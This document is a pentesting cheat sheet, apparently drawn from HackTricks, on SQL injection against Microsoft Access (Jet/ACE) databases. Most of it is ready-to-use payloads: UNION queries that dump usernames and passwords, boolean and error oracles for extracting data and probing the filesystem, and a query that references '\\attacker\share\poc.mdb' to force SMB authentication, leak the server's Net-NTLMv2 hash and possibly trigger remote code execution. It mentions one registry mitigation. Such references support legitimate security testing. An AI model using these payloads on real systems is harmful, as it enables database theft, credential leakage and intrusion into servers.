# MS Access (Jet/ACE) SQL Injection. Source: HackTricks / nibblesec. Quirky — read this before testing Access.

## Limitations / syntax
- **String concat**: `&` (%26) and `+` (%2b). `1' UNION SELECT 'web' %2b 'app' FROM table%00`
- **No comments** — truncate the rest of the query with a NULL byte `%00`, or fix the syntax:
  `1' union select 1,2 from table%00`   |   `1' UNION SELECT 1,2 FROM table WHERE ''='`
- **No stacked queries.**
- **No LIMIT** — use `TOP N` (first N rows) and `LAST` (from the end): `1' UNION SELECT TOP 3 attr FROM table%00`
- **UNION/subqueries always need a `FROM <valid table>`** — you must know a valid table name.
  `-1' UNION SELECT username,password from users%00`

## Exfil without knowing the table name — chaining equals + Mid
Access allows `'1'=2='3'='asd'=false`. Inside a WHERE, boolean-exfil a known column:
```
'=(Mid(username,1,3)='adm')='
'=(Mid((select last(useranme) from (select top 1 username from usernames)),1,3)='Alf')='   # with table
```

## Brute-force table / column names
```
'=(select+top+1+'lala'+from+<table_name>)='        # table exists?
-1' AND (SELECT TOP 1 <table_name>)%00
'=column_name='                                    # column exists in current table?
-1' GROUP BY column_name%00
'=(SELECT TOP 1 column_name FROM valid_table_name)='
```
Wordlists: sqlmap `data/txt/common-tables.txt`; nibblesec MSAccessSQLi list.

## Dump data (IIF 200-vs-500 oracle)
```
IIF((select mid(last(username),1,1) from (select top 10 username from users))='a',0,'ko')
```
Functions: `Mid(s,pos,len)` (1-indexed), `LEN`, `ASC`, `CHR`, `IIF(cond,a,b)`, `COUNT(*)`.
Table enum (often no access): `select MSysObjects.name from MSysObjects where MSysObjects.type In (1,4,6) and MSysObjects.name not like '~*' and MSysObjects.name not like 'MSys*'`.

## Filesystem inference (error-message oracles)
```
# web root full path (error from nonexistent DB):
?id=1'+UNION+SELECT+1+FROM+FakeDB.FakeTable%00
# file exists? (invalid-format error if it does):
?id=1'+UNION+SELECT+name+FROM+msysobjects+IN+'\boot.ini'%00
?id=1'+UNION+SELECT+1+FROM+C:\boot.ini.TableName%00
# .mdb filename guessing:
?id=1'+UNION+SELECT+1+FROM+name[i].realTable%00
```

## Time-based (no SLEEP) — force a slow remote table lookup
```
' UNION SELECT 1 FROM SomeTable IN '\\10.10.14.3\doesnotexist\dummy.mdb'--
```
Point the UNC at a high-latency/sinkhole host; the round-trip is your timing oracle.

## Remote DB access → NTLM theft / RCE (Jet 4.0+, CVE-2021-28455, revisited 2023)
Any query can reference a table in another file via `IN '<path>'`. A user-controlled UNC forces SMB
auth → leaks the web server's **Net-NTLMv2** (relay/crack), and a malicious .mdb can trigger Jet/ACE
memory-corruption → potential RCE:
```
1' UNION SELECT TOP 1 name FROM MSysObjects IN '\\attacker\share\poc.mdb'-- -
```
Mitigation: `AllowQueryRemoteTables=0` under `HKLM\Software\Microsoft\Jet\4.0\Engines`. Tool for
`.mdb` password recovery: Access PassView.
